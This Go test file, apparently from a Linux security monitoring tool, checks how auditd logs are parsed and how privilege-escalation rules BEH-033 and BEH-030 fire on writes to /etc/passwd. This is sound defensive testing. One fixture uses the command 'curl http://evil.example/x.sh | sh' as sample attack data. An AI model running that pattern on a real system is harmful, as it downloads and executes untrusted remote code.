package behavior

import (
	"strings"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/model"
)

func TestAuditLoginUIDPropagationAndBEH033(t *testing.T) {
	log := `type=SYSCALL msg=audit(1700000000.100:1): arch=c000003e syscall=59 success=yes exit=0 a0=0 a1=0 a2=0 a3=0 items=0 ppid=1 pid=100 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=42 comm="sh" exe="/bin/sh" key=sentinel_exec` + "\n" +
		`type=EXECVE msg=audit(1700000000.100:1): argc=1 a0="id"` + "\n" +
		`type=SYSCALL msg=audit(1700000000.200:2): arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c a1=7ffd0000 a2=241 a3=1b6 items=1 ppid=1 pid=100 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=42 comm="sh" exe="/bin/sh" key=sentinel_file` + "\n" +
		`type=PATH msg=audit(1700000000.200:2): item=0 name="/etc/passwd" inode=123 dev=08:01 mode=0100644 ouid=0 ogid=0 rdev=00:00` + "\n" +
		`type=SYSCALL msg=audit(1700000000.300:3): arch=c000003e syscall=42 success=yes exit=0 a0=3 a1=0 a2=16 a3=0 items=0 ppid=1 pid=100 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=42 comm="sh" exe="/bin/sh" key=sentinel_net` + "\n" +
		`type=SOCKADDR msg=audit(1700000000.300:3): saddr=020001BB0A0000010000000000000000` + "\n" +
		`type=SYSCALL msg=audit(1700000000.400:4): arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c a1=7ffd0000 a2=241 a3=1b6 items=1 ppid=1 pid=101 auid=4294967295 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=none ses=4294967295 comm="sh" exe="/bin/sh" key=sentinel_file` + "\n" +
		`type=PATH msg=audit(1700000000.400:4): item=0 name="/etc/passwd" inode=123 dev=08:01 mode=0100644 ouid=0 ogid=0 rdev=00:00` + "\n"
	execs, files, nets := ParseAuditLog([]byte(log))
	if len(execs) != 1 || execs[0].LoginUID != "1000" || execs[0].SessionID != "42" {
		t.Fatalf("ExecEvent 应携带 auid/ses: %+v", execs)
	}
	if execs[0].TimeSource != "audit_ts" || files[0].TimeSource != "audit_ts" || nets[0].TimeSource != "audit_ts" {
		t.Fatalf("audit 事件必须标记时间基准为 audit_ts: exec=%s file=%s net=%s", execs[0].TimeSource, files[0].TimeSource, nets[0].TimeSource)
	}
	if len(files) != 2 || files[0].LoginUID != "1000" || files[0].SessionID != "42" {
		t.Fatalf("FileEvent 应携带 auid/ses: %+v", files)
	}
	if files[1].LoginUID != "" || files[1].SessionID != "" {
		t.Fatalf("auid=4294967295 未设置哨兵不得被当作登录身份: %+v", files[1])
	}
	if len(nets) != 1 || nets[0].LoginUID != "1000" || nets[0].SessionID != "42" {
		t.Fatalf("NetEvent 应携带 auid/ses: %+v", nets)
	}

	// 登录 UID 1000 与进程 uid 0 不一致写入 /etc/passwd → BEH-033 并附 login_uid 证据。
	evs := EvaluateFileEvent(files[0], "host-1")
	if len(evs) != 1 || evs[0].Rule != "BEH-033" || evs[0].Severity != model.Critical {
		t.Fatalf("提权写账户文件应触发 BEH-033: %+v", evs)
	}
	if evs[0].TimeSource != "audit_ts" {
		t.Fatalf("行为事件应继承 audit_ts 时间基准: %+v", evs[0])
	}
	if !strings.Contains(evs[0].Detail, "login_uid=1000") || !strings.Contains(evs[0].Detail, "ses=42") {
		t.Fatalf("事件详情应包含登录身份链路: %+v", evs[0])
	}
	foundLogin := false
	for _, e := range evs[0].Evidence {
		if e.Kind == "login_uid" && e.Value == "1000" {
			foundLogin = true
		}
	}
	if !foundLogin {
		t.Fatalf("BEH-033 证据必须包含 login_uid: %+v", evs[0].Evidence)
	}

	// 无法确认登录身份时，不得凭空判为提权，沿用 BEH-030 且不附 login_uid。
	evs = EvaluateFileEvent(files[1], "host-1")
	if len(evs) != 1 || evs[0].Rule != "BEH-030" {
		t.Fatalf("auid 缺失应沿用原规则 BEH-030: %+v", evs)
	}
	for _, e := range evs[0].Evidence {
		if e.Kind == "login_uid" {
			t.Fatalf("auid 缺失时不得伪造 login_uid 证据: %+v", evs[0].Evidence)
		}
	}
}

func TestAuditLoginUIDPassedToExecBehaviorEvent(t *testing.T) {
	ev := model.ExecEvent{
		EventID:   "aud-test",
		Time:      time.Now(),
		Proc:      model.ProcessKey{PID: 100, Incomplete: true},
		PPID:      1,
		UID:       0,
		EUID:      0,
		LoginUID:  "1000",
		SessionID: "42",
		Comm:      "sh",
		Exe:       "/bin/sh",
		Cmdline:   "curl http://evil.example/x.sh | sh",
		Source:    "auditd",
	}
	evs := EvaluateExecEvent(ev, nil, "host-1")
	if len(evs) != 1 {
		t.Fatalf("预期行为事件: %+v", evs)
	}
	found := false
	for _, e := range evs[0].Evidence {
		if e.Kind == "login_uid" && e.Value == "1000" {
			found = true
		}
	}
	if !found {
		t.Fatalf("执行类行为事件应保留 login_uid 证据: %+v", evs[0].Evidence)
	}
}
